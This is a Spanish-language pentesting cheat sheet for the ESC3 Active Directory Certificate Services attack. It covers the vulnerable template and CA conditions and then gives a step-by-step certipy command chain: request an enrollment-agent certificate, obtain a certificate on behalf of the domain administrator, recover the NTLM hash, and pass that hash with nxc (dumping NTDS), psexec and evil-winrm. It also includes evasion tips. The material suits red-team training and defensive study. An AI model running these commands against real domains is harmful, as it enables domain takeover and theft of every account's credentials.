# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC3

# ESC 3 - Enrollment Agent Template
## ¿Por qué funciona?

* Un certificado con EKU **Certificate Request Agent** permite pedir certificados **en nombre de otro usuario** (enroll-on-behalf-of)
* La CA confía en el Enrollment Agent → emite el segundo certificado a nombre de la víctima sin validar nada más
* Si el segundo template tiene **EKU de autenticación** → el DC acepta ese certificado en **PKINIT** como la víctima
* Por defecto la CA **no tiene restricciones** de Enrollment Agent → podemos pedir a nombre de cualquier usuario, incluido Domain Admin

! Se necesitan **dos templates**: uno para obtener el certificado de agente y otro para pedir a nombre de la víctima
! El template `User` (schema v1) es el objetivo típico del segundo paso

---

El template emite certificados con EKU **Certificate Request Agent**. Con ese certificado podemos solicitar, en otro template, un certificado a nombre de cualquier usuario y autenticarnos como él.

Requisitos (todos deben cumplirse):

**Template 1 (agente):**
* **Enrollment Rights** → un grupo al que pertenecemos
* **Extended Key Usage** → `Certificate Request Agent` (OID `1.3.6.1.4.1.311.20.2.1`)
* **Requires Manager Approval** → `False`
* **Authorized Signatures Required** → `0`

**Template 2 (víctima):**
* **Enrollment Rights** → un grupo al que pertenecemos
* **Schema Version** → `1`, o schema `2+` con `Authorized Signatures Required: 1` y Application Policy `Certificate Request Agent`
* **EKU de autenticación** → `Client Authentication`, `Smart Card Logon`, etc.
* **Requires Manager Approval** → `False`

**CA:**
* Sin **Enrollment Agent Restrictions** (configuración por defecto)

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
```

```bash 
# Identificar la CA, servidores de inscripción y Web Enrollment
❯ nxc ldap IP_DC -u user -p 'P@$$w0rd123!' -M adcs 

	Found PKI Enrollment Server:
	Found CN:  
```

## ESC 3: Forma 1

```bash 
Paso 1:
# Solicitar un certificado para obtener un archivo llamado 'file.pfx'
❯ certipy-ad req -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA_Name' -template 'Template_Name' -target IP_DC 

Paso 2:
# Solicitar un certificado como Administrador 
❯ certipy-ad req -u 'user@domain.local' -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA' -template 'User' -on-behalf-of 'domain.local\administrator' -pfx <file.pfx> -target IP_DC 

	# template = Se usa la plantilla 'User'
	# on-behalf-of = Mencionar que es en representación del usuario administrador

NOTA:
	- Se obtiene un archivo llamado 'administrator.pfx'

Paso 3:
# Autenticarse usando el certificado obtenido un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC

Paso 4:
# Conectarse al server como Administrator 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```